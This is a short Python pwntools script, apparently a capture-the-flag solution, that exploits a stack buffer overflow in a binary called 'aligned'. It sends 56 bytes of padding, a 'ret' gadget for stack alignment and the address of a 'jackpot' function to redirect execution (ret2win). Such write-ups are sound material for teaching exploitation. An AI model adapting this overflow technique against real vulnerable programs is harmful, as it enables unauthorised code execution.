#!/usr/bin/env python3
import sys
from pwn import *

context.log_level = "info"
context.binary = exe = ELF("./aligned")

io = process("./aligned") if len(sys.argv) > 1 and sys.argv[1] == "local" \
    else remote(sys.argv[1] if len(sys.argv) > 1 else "localhost",
                int(sys.argv[2]) if len(sys.argv) > 2 else 13372)

io.recvuntil(b"Bring a lucky charm: ")

ret = next(exe.search(asm("ret")))
jackpot = exe.symbols["jackpot"]

payload = b"A" * 56       # charm[32] + padding to saved RIP
payload += p64(ret)        # stack alignment
payload += p64(jackpot)    # ret2win
io.send(payload)

io.recvuntil(b"Place your bet: ")
io.sendline(b"1")

io.recvuntil(b"Pick a number")
io.sendline(b"1")

print(io.recvall(timeout=5).decode(errors="replace"))
io.close()